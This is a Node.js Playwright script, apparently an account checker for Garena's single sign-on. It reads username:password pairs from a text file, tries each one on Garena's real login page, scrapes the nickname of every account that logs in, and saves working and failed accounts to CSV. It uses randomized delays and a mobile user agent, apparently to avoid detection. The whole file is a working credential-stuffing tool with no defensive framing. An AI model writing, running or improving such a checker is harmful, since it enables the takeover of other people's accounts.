// bot.mjs — Garena SSO Checker (Node/Termux)
import fs from "fs";
import path from "path";
import { fileURLToPath } from "url";
import { chromium } from "playwright";
import { createObjectCsvWriter as csvWriter } from "csv-writer";
import YAML from "yaml";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const DEFAULT_CONF = {
  login_url: "https://sso.garena.com/universal/login?locale=th",
  profile_urls: ["https://account.garena.com/profile", "https://account.garena.com/"],
  timeout_ms: 25000,
  pause_between: 800,
  jitter_range: [150, 450],
  headless: true,
  concurrency: 2,
  user_agent: "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122 Mobile Safari/537.36",
  resumable: true
};

const OUT = {
  ok: path.join(__dirname, "results", "working.csv"),
  fail: path.join(__dirname, "results", "failed.csv"),
  log: path.join(__dirname, "logs", "log.txt"),
  debugDir: path.join(__dirname, "debug_dom")
};
const SEL = {
  fail: ["invalid","incorrect","wrong","error","failed","try again","ไม่ถูกต้อง","ล้มเหลว","ผิดพลาด","ไม่สำเร็จ","กรอก"],
  login: ['input[name="username"]','input[type="email"]','input[name="password"]','button[type="submit"]'],
  nick: ['[data-testid="display-name"]','input[name="displayName"]','.profile-name','.user-name','.nickname','h1','h2','span.user-name']
};

function log(msg){
  fs.mkdirSync(path.dirname(OUT.log),{recursive:true});
  const line = `[${new Date().toISOString().replace('T',' ').slice(0,19)}] ${msg}`;
  console.log(line);
  fs.appendFileSync(OUT.log, line+"\n");
}
function loadConf(){
  const p = path.join(__dirname,"config.yaml");
  if (fs.existsSync(p)) return { ...DEFAULT_CONF, ...(YAML.parse(fs.readFileSync(p,"utf-8"))||{}) };
  return DEFAULT_CONF;
}
function waitForAnyTxt(){
  log("รอไฟล์ .txt (ชื่ออะไรก็ได้) ให้วางข้าง bot.mjs");
  return new Promise(res=>{
    const seen=new Set();
    const t=setInterval(()=>{
      for(const f of fs.readdirSync(__dirname).filter(n=>n.endsWith(".txt"))){
        const full=path.join(__dirname,f);
        if(!seen.has(f) && fs.statSync(full).size>5){ clearInterval(t); log(`เจอไฟล์ ${f}`); return res(full); }
        seen.add(f);
      }
    },1200);
  });
}
function readCreds(p){
  const seen=new Set(), out=[];
  for(const s of fs.readFileSync(p,"utf-8").split(/\r?\n/)){
    if(!s || !s.includes(":")) continue;
    const [u,...r]=s.split(":"); const v=r.join(":");
    const k=`${u.trim()}:${v.trim()}`; if(seen.has(k)) continue;
    seen.add(k); out.push([u.trim(), v.trim()]);
  }
  return out;
}
async function stillOnLogin(page){
  for(const s of SEL.login){ if(await page.$(s)) return true; }
  return false;
}
async function extractNickname(page){
  for(const s of SEL.nick){
    const el=await page.$(s); if(!el) continue;
    const tag=(await el.evaluate(e=>e.tagName||"")).toLowerCase();
    try{
      const raw=tag==="input"? await el.inputValue() : await el.innerText();
      const name=(raw||"").trim().replace(/\n+/g," ");
      if(name) return name;
    }catch{}
  }
  return null;
}
async function loginThenGetProfile(browser, conf, u, p){
  const ctx=await browser.newContext({ userAgent: conf.user_agent });
  const page=await ctx.newPage();
  try{
    await page.goto(conf.login_url,{waitUntil:"domcontentloaded",timeout:conf.timeout_ms});
    for(const s of ['input[name="username"]','input[type="email"]','input[type="text"]']){ const el=await page.$(s); if(el){ await el.fill(u); break; } }
    for(const s of ['input[name="password"]','input[type="password"]']){ const el=await page.$(s); if(el){ await el.fill(p); break; } }
    const btn=await page.$('button[type="submit"]'); if(btn) await btn.click(); else await page.keyboard.press("Enter");
    try{ await page.waitForLoadState("networkidle",{timeout:conf.timeout_ms}); }catch{ await page.waitForTimeout(1500); }
    const html=(await page.content()).toLowerCase();
    if(await stillOnLogin(page)){ const kw=SEL.fail.find(w=>html.includes(w)); await ctx.close(); return [null,`login_fail:${kw||"login_form_present"}`]; }
    let nick=null;
    for(const url of conf.profile_urls){
      try{ await page.goto(url,{waitUntil:"domcontentloaded",timeout:conf.timeout_ms}); await page.waitForTimeout(600); nick=await extractNickname(page); if(nick) break; }
      catch(e){ log(`warn [${u}] ${url}: ${e}`); }
    }
    if(!nick){
      fs.mkdirSync(OUT.debugDir,{recursive:true});
      const dump=path.join(OUT.debugDir,`last_${u.replace(/[^a-zA-Z0-9_.-]+/g,"_")}_${Date.now()}.html`);
      fs.writeFileSync(dump, await page.content(),"utf-8");
      await ctx.close(); return [null,`no_nickname_selector; saved:${dump}`];
    }
    await ctx.close(); return [nick,"ok"];
  }catch(e){ await ctx.close(); return [null,`exception:${e}`]; }
}
async function main(){
  const conf=loadConf();
  fs.mkdirSync("results",{recursive:true}); fs.mkdirSync("logs",{recursive:true});
  const wOK=csvWriter({path:OUT.ok, header:[{id:"username",title:"username"},{id:"nickname",title:"nickname"}], append: fs.existsSync(OUT.ok)});
  const wFail=csvWriter({path:OUT.fail, header:[{id:"username",title:"username"},{id:"reason",title:"reason"}], append: fs.existsExists? true : fs.existsSync(OUT.fail) });
  const txt=await waitForAnyTxt(); const creds=readCreds(txt); if(!creds.length){ log("ไฟล์ว่าง"); return; }
  const browser=await chromium.launch({ headless: conf.headless });
  let ok=0, fail=0;
  for(const [u,p] of creds){
    log(`start ${u}`);
    const [nick,reason]=await loginThenGetProfile(browser,conf,u,p);
    if(nick){ await wOK.writeRecords([{username:u,nickname:nick}]); ok++; }
    else{ await wFail.writeRecords([{username:u,reason}]); fail++; }
    const base=conf.pause_between||800, [a,b]=conf.jitter_range||[150,450];
    await new Promise(r=>setTimeout(r, base + Math.floor(Math.random()*(b-a)+a)));
  }
  await browser.close();
  log(`SUMMARY ok=${ok} fail=${fail} total=${ok+fail}`);
}
main().catch(e=>{ console.error(e); process.exit(1); });
